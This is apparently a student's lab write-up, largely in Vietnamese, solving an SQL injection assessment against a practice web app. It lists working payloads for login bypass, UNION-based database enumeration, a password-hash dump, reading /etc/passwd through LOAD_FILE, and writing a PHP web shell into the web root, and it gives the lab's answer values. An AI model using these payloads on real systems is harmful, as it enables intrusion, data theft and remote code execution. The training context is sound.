
Cheatsheet dễ quan sát
![[SQL Injection Fundamentals - cheatsheet.pdf]]
## Scenario

You have been contracted by `chattr GmbH` to conduct a penetration test of their web application. In light of a recent breach of one of their main competitors, they are particularly concerned with `SQL injection vulnerabilities` and the damage the discovery and successful exploitation of this attack could do to their public image and bottom line.

They provided a target IP address and no further information about their website. Perform an assessment specifically focused on testing for SQL injection vulnerabilities on the web application from a "black box" approach.



# Default username có thể không có hoặc đã bị thay đổi

- Trong các trang web được tạo ra, việc xóa tên hoặc thay đổi tên đăng nhập, mặc dù không hoàn toàn tránh được SQLi nhưng cũng góp phần bảo vệ ứng dụng này khỏi bị Authentication Bypass

Trong trường hợp này Attacker không có căn cứ username để thực hiện auth bypass
![[Pasted image 20270101000119.png]]



giờ đến trang đăng ký tài khoản: có vẻ như invitation code là chỗ "có thể" inject được
![[Pasted image 20270101000243.png]]


Sử dụng burp-suite thấy rằng khi gửi POST request vào /api/register.php thông qua nút create account


![[Pasted image 20270101000709.png]]


có vẻ như đang thực hiện query như sau: ... IF (SELECT invite_code from invite_code_db where invite_code = 'input', INSERT(username, password) credentials,), redirect invalid code page.... hay nói ngắn gọn là

SELECT invite_code FROM invite_code_db where invite_code = 'input' (với format ở đoạn input có thể thay đổi kiểu "input" hay 'input'))

![[Pasted image 20270101001208.png]]

thay input bằng `or '1' = '1` thì ta được redirect successfully

vậy là tôi login vào được
![[Pasted image 20270101001341.png]]


trang web đáng chú ý
![[Pasted image 20270101001555.png]]



cái thanh search in conversation rất đáng chú ý

Khi tôi thử `abc') UNION SELECT 1,2,3,4 -- -` thì ra kết quả chỉ hiển thị 3,4

![[Pasted image 20270101001839.png]]


Có vẻ như query của bài này là

`SELECT * FROM message_db where (msg = 'input')` và theo output của UNION injection thì có vẻ đang lấy 4 cột của message_db

# Database Enumeration

`abc') UNION SELECT 1,2,3,@@version -- -` sử dụng input này cho ra version của DB và biết được đang sử dụng MariaDB (gần giống Mysql)
![[Pasted image 20270101002512.png]]


# Trả lời câu hỏi
### Task 1: What is the password hash for the user 'admin'?

Bằng cách sử dụng SQL-injection, ta enumerate database

abc') UNION SELECT 1,2,3,4 -- -

`abc') UNION SELECT 1,2,3,user() -- -`  phát hiện current user
![[Pasted image 20270101003730.png]]

`abc') UNION SELECT 1,2,3,schema_name from INFORMATION_SCHEMA.SCHEMATA -- -`: phát hiện database chattr
![[Pasted image 20270101003958.png]]

`abc') UNION SELECT 1,2,TABLE_NAME,TABLE_SCHEMA from INFORMATION_SCHEMA.TABLES where table_schema = 'chattr' -- -`
![[Pasted image 20270101004410.png]]

Phát hiện ra tận 3 table trong database chattr trong đó đáng chú ý là database chattr

`abc') UNION SELECT 1,2,TABLE_NAME,COLUMN_NAME from INFORMATION_SCHEMA.COLUMNS where table_name='Users' and TABLE_SCHEMA='chattr'-- -`

Phát hiện columm username và password trong tale Users của database chattr
![[Pasted image 20270101004732.png]]


`abc') UNION SELECT 1,2,username,password from chattr.Users-- -`


![[Pasted image 20270101005002.png]]

Answer: `$argon2i$v=19$m=2048,t=4,p=3$dk4wdDBraE0zZVllcEUudA$CdU8zKxmToQybvtHfs1d5nHzjxw9DhkdcVToq6HTgvU`

### Task 2: What is the root path of the web application?

Phát hiện được nginx web server thông qua lệnh curl ta sẽ thực hiện enumerate vào config file của nginx với mục đích tìm ra root directory mà web đang sử dụng

Kiểm chứng đọc OS file system của database
`abc') UNION SELECT 1,2,LOAD_FILE("/etc/passwd"), 4-- - `
![[Pasted image 20270101005428.png]]

tìm kiếm trên file /etc/nginx/sites-available/default"
`abc') UNION SELECT 1,2,LOAD_FILE("/etc/nginx/sites-available/default"), 4-- -`


phát hiện được root directory của web là /var/www/chattr-prod
![[Pasted image 20270101010004.png]]

Answer: /var/www/chattr-prod
### Task 3: Achieve remote code execution, and submit the contents of /flag_XXXXXX.txt below.

Thực hiện viết lệnh file bằng cách sử dụng lệnh SQL injection trên, Attacker viết file webshell vào root directory được nhắc tới ở task 2 từ đó có được web shell

`abc') UNION SELECT "","", "", '<?php system($_REQUEST[0]); ?>' into outfile '/var/www/chattr-prod/shell.php'-- -`


![[Pasted image 20270101010414.png]]


Đọc flag
![[Pasted image 20270101010517.png]]


Answer: 061b1aeb94dec6bf5d9c27032b3c1d8d
